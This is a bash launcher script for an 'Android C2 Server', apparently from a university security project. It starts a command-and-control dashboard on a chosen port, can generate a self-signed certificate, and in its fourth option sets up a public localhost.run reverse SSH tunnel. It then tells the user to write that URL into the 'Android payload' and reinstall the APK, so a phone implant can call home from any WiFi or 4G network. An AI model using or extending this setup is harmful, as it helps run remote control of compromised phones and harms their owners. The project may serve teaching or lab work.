#!/bin/bash
# Get the directory where this script is located
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SERVER_DIR="$SCRIPT_DIR/server"

cd "$SERVER_DIR"

MY_IP=$(ip addr show | grep "inet " | grep -v "127.0.0.1" | head -1 | awk '{print $2}' | cut -d'/' -f1)

echo "╔══════════════════════════════════════════════════════════════╗"
echo "║  Android C2 Server                              ║"
echo "╚══════════════════════════════════════════════════════════════╝"
echo ""
echo "Project: $SCRIPT_DIR"
echo ""
echo "Your IP addresses:"
ip addr show | grep "inet " | grep -v "127.0.0.1" | awk '{print "  " $2}'
echo ""
echo "═══════════════════════════════════════════════════════════════"
echo "  CHOOSE YOUR SETUP:"
echo "═══════════════════════════════════════════════════════════════"
echo ""
echo "  [1] LOCAL ONLY (port 8080) - Same WiFi only"
echo "      Dashboard: http://$MY_IP:8080"
echo ""
echo "  [2] PORT 80 (HTTP) - Same WiFi, no port needed in URL"
echo "      Dashboard: http://$MY_IP"
echo "      Requires: sudo"
echo ""
echo "  [3] PORT 443 (HTTPS) - Works through most firewalls"
echo "      Dashboard: https://$MY_IP"
echo "      Requires: sudo + SSL cert"
echo ""
echo "  [4] GLOBAL TUNNEL (localhost.run) - Works from ANY WiFi/4G"
echo "      Creates public URL accessible worldwide"
echo "      No router config needed!"
echo ""
echo "═══════════════════════════════════════════════════════════════"

read -p "Select option [1-4]: " choice

case $choice in
    1)
        echo "[*] Starting on port 8080..."
        python3 app.py 8080
        ;;
    2)
        echo "[*] Starting on port 80 (requires sudo)..."
        sudo python3 app.py 80
        ;;
    3)
        echo "[*] Starting on port 443 (requires sudo + SSL)..."
        # Generate self-signed cert if not exists
        if [ ! -f "$SERVER_DIR/server.crt" ]; then
            echo "[*] Generating self-signed SSL certificate..."
            openssl req -x509 -newkey rsa:4096 -keyout "$SERVER_DIR/server.key" -out "$SERVER_DIR/server.crt" -days 365 -nodes -subj "/C=AU/ST=Victoria/L=Melbourne/O=Uni/OU=Security/CN=$MY_IP"
        fi
        sudo python3 app.py 443
        ;;
    4)
        echo "[*] Starting on port 8080 + localhost.run tunnel..."
        echo ""
        echo "═══════════════════════════════════════════════════════════════"
        echo "  GLOBAL TUNNEL SETUP"
        echo "═══════════════════════════════════════════════════════════════"
        echo ""
        echo "Step 1: Start server in this terminal (keep running)"
        echo ""
        python3 app.py 8080 &
        SERVER_PID=$!
        echo ""
        echo "Step 2: In a NEW terminal, run:"
        echo "  ssh -R 80:localhost:8080 nokey@localhost.run"
        echo ""
        echo "Step 3: Copy the HTTPS URL it gives you"
        echo ""
        echo "Step 4: Update Android payload with that URL"
        echo "  Edit: android/app/src/main/java/com/uni/c2/MainActivity.java"
        echo "  Change: YOUR_SERVER_IP to the localhost.run URL"
        echo ""
        echo "Step 5: Rebuild APK and install on phone"
        echo ""
        echo "Phone will now connect from ANY WiFi or 4G!"
        echo ""
        echo "Press Ctrl+C to stop server..."
        wait $SERVER_PID
        ;;
    *)
        echo "[*] Default: port 8080"
        python3 app.py 8080
        ;;
esac
